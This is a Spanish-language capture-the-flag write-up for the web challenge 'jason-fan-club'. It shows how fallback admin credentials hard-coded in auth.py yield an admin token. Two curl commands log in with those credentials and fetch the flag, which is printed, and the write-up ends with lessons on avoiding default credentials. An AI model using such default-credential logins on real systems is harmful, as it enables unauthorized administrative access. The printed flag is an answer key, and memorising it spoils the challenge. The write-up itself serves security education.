# 95 — jason-fan-club

- **Categoría:** `web`
- **Puntos:** `200`
- **ID CTFd:** `88`

## Objetivo

Inspeccionar el código fuente de autenticación en `app.py` y `auth.py` del servicio `http://ctf.openpandora.tech:18082/` para obtener un token con rol `admin` y recuperar la bandera en `/img`.

## Análisis paso a paso

1. **Revisión de `auth.py` y `app.py`:**
   En `auth.py` se define la clase `admin` con valores por defecto tomados de variables de entorno:
   ```python
   class admin:
       username = os.environ.get("ADMIN", "admin-owo")
       age = int(os.environ.get("ADMINAGE", "30"))
   ```
   En `app.py`, el endpoint `POST /login` asigna `role="admin"` únicamente cuando `username == auth.admin.username and age == auth.admin.age`, y la edad `30` pasa las validaciones (`age >= 10` y fuera del rango `[18, 22]`).

2. **Verificación de credenciales por defecto:**
   Al enviar `{"username": "admin-owo", "age": 30}` a `POST /login`, el servidor emite una *cookie* `token` firmada cuyo *payload* hexadecimal decodificado contiene `"role": "admin"`. Consultando `GET /img` con dicha *cookie* se obtiene directamente la bandera.

## Procedimiento reproducible

```bash
curl -s -c cookies.txt -X POST http://ctf.openpandora.tech:18082/login \
  -H "Content-Type: application/json" \
  -d '{"username":"admin-owo","age":30}'

curl -s -b cookies.txt http://ctf.openpandora.tech:18082/img
```

## Resultado

`HVM{j4s0ns_t0k3n_n0t_s0_s3cr3t}`

## Lecciones aprendidas

- Nunca se deben dejar credenciales administrativas por defecto en código fuente (`os.environ.get(..., "admin-owo")`) cuando el archivo se distribuye o puede quedar sin sobreescribir en despliegue.
- Validar las variables de entorno críticas al arranque (fallando si faltan en lugar de usar *fallbacks* predecibles) evita accesos administrativos triviales.
